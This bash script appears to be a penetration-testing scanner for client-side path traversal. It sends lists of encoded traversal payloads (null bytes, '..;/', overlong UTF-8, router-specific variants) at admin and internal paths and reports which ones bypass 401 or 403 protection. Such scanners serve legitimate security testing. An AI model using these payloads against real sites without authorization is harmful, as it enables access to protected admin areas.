#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to test for client-side path traversal"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
FINDINGS=()

PROTECTED_PATHS=(
  "/admin"
  "/admin/dashboard"
  "/admin/users"
  "/admin/settings"
  "/internal"
  "/management"
  "/private"
  "/api/admin"
  "/api/internal"
  "/account/admin"
  "/dashboard/admin"
  "/settings/admin"
  "/config"
  "/debug"
  "/panel"
  "/backoffice"
)

SPA_ROUTES=(
  "/app"
  "/app/dashboard"
  "/app/admin"
  "/home"
  "/dashboard"
  "/account"
  "/settings"
  "/profile"
)

detect_spa() {
  local url="$1"
  local response
  response=$(curl -sk -m 15 "$url" 2>/dev/null) || true

  local spa_type="none"

  # React detection
  if echo "$response" | grep -qiE "react|__REACT_ROOT__|ReactDOM|createRoot"; then
    spa_type="react"
  # Vue detection
  elif echo "$response" | grep -qiE "vue|__VUE__|v-app|data-v-"; then
    spa_type="vue"
  # Angular detection
  elif echo "$response" | grep -qiE "ng-version|angular|app-root|_nghost"; then
    spa_type="angular"
  # Next.js
  elif echo "$response" | grep -qiE "__NEXT_DATA__|/_next/"; then
    spa_type="nextjs"
  fi

  echo "$spa_type"
}

test_path_traversal() {
  local base_url="$1"
  local target_path="$2"
  local traversal_payload="$3"
  local test_name="$4"

  local test_url="${base_url%/}${traversal_payload}"
  local normal_url="${base_url%/}${target_path}"

  # Get normal response for comparison
  local normal_code normal_size
  normal_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" --max-redirs 0 "$normal_url" 2>/dev/null) || true
  normal_size=$(curl -sk -m 15 -o /dev/null -w "%{size_download}" --max-redirs 0 "$normal_url" 2>/dev/null) || true

  # Get traversal response
  local traversal_code traversal_size traversal_body
  traversal_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" --max-redirs 0 "$test_url" 2>/dev/null) || true
  traversal_size=$(curl -sk -m 15 -o /dev/null -w "%{size_download}" --max-redirs 0 "$test_url" 2>/dev/null) || true
  traversal_body=$(curl -sk -m 15 --max-redirs 0 "$test_url" 2>/dev/null | head -c 500 || true)

  local vulnerable=false
  local severity="info"
  local detail=""

  # Check if traversal bypasses protection
  if [ "$normal_code" = "401" ] || [ "$normal_code" = "403" ]; then
    if [ "$traversal_code" = "200" ]; then
      vulnerable=true
      severity="critical"
      detail="Path traversal bypass: '$test_url' returns HTTP 200 while '$normal_url' returns $normal_code"
    fi
  fi

  # Check if different response (not 404)
  if [ "$traversal_code" != "404" ] && [ "$traversal_code" != "000" ] && \
     [ "$traversal_code" != "$normal_code" ] && [ "$normal_code" != "000" ]; then
    detail="${detail:+$detail; }Response code differs: traversal=$traversal_code vs normal=$normal_code"
  fi

  # Check if admin content in response
  if echo "$traversal_body" | grep -qiE "admin|dashboard|management|configuration|settings|users.*list|password"; then
    if [ "$traversal_code" = "200" ]; then
      vulnerable=true
      severity="high"
      detail="${detail:+$detail; }Admin/sensitive content detected in traversal response"
    fi
  fi

  [ -z "$detail" ] && detail="HTTP $traversal_code (normal: $normal_code)"

  local test_url_safe detail_safe snippet_safe payload_safe
  test_url_safe=$(echo "$test_url" | sed 's/"/\\"/g')
  detail_safe=$(echo "$detail" | sed 's/"/\\"/g')
  snippet_safe=$(echo "$traversal_body" | sed 's/"/\\"/g' | head -c 200)
  payload_safe=$(echo "$traversal_payload" | sed 's/"/\\"/g')

  echo "{\"test\":\"$test_name\",\"url\":\"$test_url_safe\",\"payload\":\"$payload_safe\",\"traversal_code\":\"$traversal_code\",\"normal_code\":\"$normal_code\",\"size_bytes\":$traversal_size,\"vulnerable\":$vulnerable,\"severity\":\"$severity\",\"detail\":\"$detail_safe\"}"
}

test_fetch_param_traversal() {
  local base_url="$1"
  local param="$2"
  local value="$3"
  local test_name="$4"

  local encoded_value
  encoded_value=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$value'))" 2>/dev/null || \
    echo "$value" | sed 's/\.\./%2E%2E/g;s/\//%2F/g')

  local test_url="${base_url%/}?${param}=${encoded_value}"

  local code size body
  code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" --max-redirs 0 "$test_url" 2>/dev/null) || true
  size=$(curl -sk -m 15 -o /dev/null -w "%{size_download}" --max-redirs 0 "$test_url" 2>/dev/null) || true
  body=$(curl -sk -m 15 --max-redirs 0 "$test_url" 2>/dev/null | head -c 300 || true)

  local vulnerable=false
  local severity="info"
  local detail="HTTP $code - param traversal test"

  if [ "$code" = "200" ] && echo "$body" | grep -qiE "/etc/passwd|root:|admin|internal|config"; then
    vulnerable=true
    severity="high"
    detail="Path traversal via parameter: sensitive content detected"
  fi

  if [ "$code" = "200" ] && echo "$value" | grep -q "\.\./"; then
    detail="Traversal payload accepted: $code"
  fi

  local url_safe detail_safe snippet_safe value_safe
  url_safe=$(echo "$test_url" | sed 's/"/\\"/g')
  detail_safe=$(echo "$detail" | sed 's/"/\\"/g')
  snippet_safe=$(echo "$body" | sed 's/"/\\"/g' | head -c 200)
  value_safe=$(echo "$value" | sed 's/"/\\"/g')

  echo "{\"test\":\"$test_name\",\"url\":\"$url_safe\",\"param\":\"$param\",\"value\":\"$value_safe\",\"http_code\":\"$code\",\"size_bytes\":$size,\"vulnerable\":$vulnerable,\"severity\":\"$severity\",\"detail\":\"$detail_safe\",\"snippet\":\"$snippet_safe\"}"
}

echo "[*] Starting client-side path traversal check on $TARGET" >&2

# Detect SPA type
echo "[*] Detecting SPA framework..." >&2
SPA_TYPE=$(detect_spa "$TARGET")
echo "[*] SPA type: $SPA_TYPE" >&2

# Test 1: SPA route-based path traversal
for protected_path in "${PROTECTED_PATHS[@]}"; do
  normal_code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" --max-redirs 0 "${TARGET%/}${protected_path}" 2>/dev/null) || true

  # Generate traversal payloads for this protected path
  TRAVERSAL_PAYLOADS=(
    "/app/../${protected_path#/}"
    "/app/user/../../${protected_path#/}"
    "/dashboard/../${protected_path#/}"
    "/home/../../${protected_path#/}"
    "/app/..%2F${protected_path#/}"
    "/app/..;/${protected_path#/}"
    "/api/users/..${protected_path}"
    "/api/data/..${protected_path}"
    "/${protected_path#/}%00"
    "/${protected_path#/}%09"
    "/${protected_path#/}%20"
  )

  for payload in "${TRAVERSAL_PAYLOADS[@]}"; do
    RESULT=$(test_path_traversal "$TARGET" "$protected_path" "$payload" "spa_route_traversal_${protected_path//\//_}")
    FINDINGS+=("$RESULT")
  done
done

# Test 2: Parameter-based traversal (URL/path params passed to fetch)
FETCH_PARAMS=("url" "path" "redirect" "next" "return" "file" "page" "view" "resource" "src" "href" "link" "location" "target")
TRAVERSAL_VALUES=(
  "../../../admin"
  "../../admin/dashboard"
  "../admin"
  "..%2F..%2Fadmin"
  "..%2fadmin"
  "%2e%2e%2fadmin"
  "....//admin"
  "..%c0%afadmin"
  "..%ef%bc%8fadmin"
)

for path in "${SPA_ROUTES[@]}"; do
  url="${TARGET%/}${path}"
  code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" "$url" 2>/dev/null) || true
  [ "$code" = "000" ] || [ "$code" = "404" ] && continue

  for param in "${FETCH_PARAMS[@]}"; do
    for value in "${TRAVERSAL_VALUES[@]}"; do
      RESULT=$(test_fetch_param_traversal "$url" "$param" "$value" "fetch_param_traversal_${param}")
      FINDINGS+=("$RESULT")
    done
  done
  break  # Test only first active SPA route
done

# Test 3: React/Vue/Angular specific router traversal
case "$SPA_TYPE" in
  "react"|"nextjs")
    REACT_TRAVERSALS=(
      "/app/user/%2e%2e/admin"
      "/app/%2e%2e/admin/dashboard"
    )
    for traversal in "${REACT_TRAVERSALS[@]}"; do
      RESULT=$(test_path_traversal "$TARGET" "/admin" "$traversal" "react_router_traversal")
      FINDINGS+=("$RESULT")
    done
    ;;
  "vue")
    VUE_TRAVERSALS=(
      "/app%2F..%2Fadmin"
      "/%23/../admin"
    )
    for traversal in "${VUE_TRAVERSALS[@]}"; do
      RESULT=$(test_path_traversal "$TARGET" "/admin" "$traversal" "vue_router_traversal")
      FINDINGS+=("$RESULT")
    done
    ;;
  "angular")
    ANGULAR_TRAVERSALS=(
      "/app(secondary:admin)"
      "/%2F..%2F..%2Fadmin"
    )
    for traversal in "${ANGULAR_TRAVERSALS[@]}"; do
      RESULT=$(test_path_traversal "$TARGET" "/admin" "$traversal" "angular_router_traversal")
      FINDINGS+=("$RESULT")
    done
    ;;
esac

# Test 4: Hash-based routing traversal (single-page apps)
HASH_TRAVERSALS=(
  "/#/../admin"
  "/#/../../admin"
  "/#/%2e%2e/admin"
  "/?#/../admin"
)

for hash_traversal in "${HASH_TRAVERSALS[@]}"; do
  test_url="${TARGET%/}${hash_traversal}"
  code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" --max-redirs 0 "$test_url" 2>/dev/null) || true
  FINDINGS+=("{\"test\":\"hash_routing_traversal\",\"url\":\"$(echo "$test_url" | sed 's/"/\\"/g')\",\"payload\":\"$(echo "$hash_traversal" | sed 's/"/\\"/g')\",\"http_code\":\"$code\",\"vulnerable\":false,\"severity\":\"info\",\"detail\":\"Hash-based routing traversal test (requires JavaScript execution to verify)\"}")
done

FINDINGS_JSON=$(printf '%s\n' "${FINDINGS[@]}" | jq -s '.')
VULNERABLE_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.vulnerable == true)] | length')
CRITICAL_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.severity == "critical")] | length')
HIGH_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.severity == "high")] | length')

cat > "$OUTPUT_DIR/client_path_traversal_results.json" <<EOF
{
  "scan_type": "client_path_traversal",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "spa_type_detected": "$SPA_TYPE",
  "note": "Hash-based routing traversal tests require JavaScript execution to verify. Use browser-based testing for complete coverage.",
  "summary": {
    "total_tests": ${#FINDINGS[@]},
    "vulnerable_count": $VULNERABLE_COUNT,
    "critical_count": $CRITICAL_COUNT,
    "high_count": $HIGH_COUNT
  },
  "findings": $FINDINGS_JSON
}
EOF

echo "[*] Client-side path traversal check complete. Results: $OUTPUT_DIR/client_path_traversal_results.json" >&2
echo "[*] Vulnerable: $VULNERABLE_COUNT (Critical: $CRITICAL_COUNT, High: $HIGH_COUNT)" >&2

exit 0
